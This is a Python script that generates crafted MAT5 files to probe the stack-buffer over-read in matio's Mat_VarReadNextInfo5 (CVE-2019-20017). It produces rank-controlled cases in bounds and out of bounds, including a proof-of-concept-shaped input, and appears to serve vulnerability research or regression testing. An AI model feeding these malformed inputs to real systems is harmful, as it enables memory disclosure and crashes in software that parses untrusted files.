#!/usr/bin/env python3
"""Generate MAT5 files that probe the Mat_VarReadNextInfo5 dims-copy over-read
invariant of matio.cve-2019-20017.

Each file is a single top-level compressed MAT5 variable: a MAT_C_DOUBLE
matrix whose dimensions subelement reports a chosen byte count (rank*4).
Mat_VarReadNextInfo5 reads this top-level matrix directly (it never recurses
into ReadNextCell or ReadNextStructField, which is what separates this CVE
from matio.cve-2019-20018).  Two stream shapes are produced:
  - do_clean=0 (stack-alias): the zlib stream ends right after the 8-byte
    dims tag, so InflateRankDims bails before allocating dims, leaving dims
    aliased to the 16-word stack buffer uncomp_buf while matvar->rank is set
    from the file.
  - do_clean=1 (heap): the dims data is present and the stream is complete,
    so InflateRankDims calloc's a separate dims buffer sized to the rank.

InflateRankDims takes the stack branch only when 4*(bytecount_padded+2)<=64,
i.e. byte count <= 14 (dims <= 2); any larger byte count that reaches the
buffer-choice line takes the heap branch (do_clean=1) with a clean stream.
The over-read occurs on the stack-alias shape exactly when matvar->rank > 14
(the copy loop reads dims[14]=uncomp_buf[16], one past the 64-byte buffer).

Usage: varinfo5_make_cases.py OUTDIR HEADER128
HEADER128 is a file holding a valid 128-byte MAT5 header (copied from the PoC).
Not a driver against the library API: these are input files for matdump.
"""
import os, sys, struct, zlib

MAT_T_INT8=1; MAT_T_INT32=5; MAT_T_UINT32=6; MAT_T_MATRIX=14; MAT_T_COMPRESSED=15
MAT_C_DOUBLE=6

def u32(x): return struct.pack('<I', x & 0xffffffff)

def sub(typ, data):
    # 8-byte tag + data padded to a multiple of 8
    pad = (-len(data)) % 8
    return u32(typ) + u32(len(data)) + data + b'\x00'*pad

def build_uncompressed(dims_size, with_dims_data, elem_class=MAT_C_DOUBLE):
    # top-level matrix body read by Mat_VarReadNextInfo5
    af = sub(MAT_T_UINT32, u32(elem_class) + u32(0))           # array flags
    dims_tag = u32(MAT_T_INT32) + u32(dims_size)               # the crafted dims tag
    if with_dims_data:
        ndims = dims_size // 4
        data = b''.join(u32(1) for _ in range(ndims))
        pad = (-len(data)) % 8
        body = af + dims_tag + data + b'\x00'*pad + sub(MAT_T_INT8, b'')
    else:
        body = af + dims_tag   # stream ends right after the dims tag
    matrix = u32(MAT_T_MATRIX) + u32(len(body)) + body
    return matrix

def wrap(header, uncompressed):
    z = zlib.compress(uncompressed, 6)
    return header + u32(MAT_T_COMPRESSED) + u32(len(z)) + z

def main():
    outdir, hdrfile = sys.argv[1], sys.argv[2]
    header = open(hdrfile,'rb').read()[:128]
    assert len(header)==128
    os.makedirs(outdir, exist_ok=True)
    # (name, dims_size_bytes, with_dims_data)
    cases = [
        ("c_rank2",   8,     False),   # rank 2, stack-alias, in bounds
        ("c_rank13",  52,    False),   # rank 13, in bounds (dims[12]=ub[14])
        ("c_rank14",  56,    False),   # rank 14, last in-bounds (dims[13]=ub[15])
        ("c_rank15",  60,    False),   # rank 15, over-read (dims[14]=ub[16])
        ("c_rank16",  64,    False),   # rank 16, over-read
        ("c_rankbig", 65544, False),   # rank 16386, over-read (PoC shape)
        ("c_rank15_heap", 60, True),   # rank 15 but heap-backed dims (do_clean=1)
        ("c_rank2_heap",   8, True),   # rank 2 heap-backed, in bounds
    ]
    for name, sz, wd in cases:
        data = wrap(header, build_uncompressed(sz, wd))
        with open(os.path.join(outdir, name), 'wb') as f:
            f.write(data)
        print("%-16s dims_size=%-6d rank=%-6d with_data=%s bytes=%d"%(name, sz, sz//4, wd, len(data)))

if __name__=='__main__':
    main()
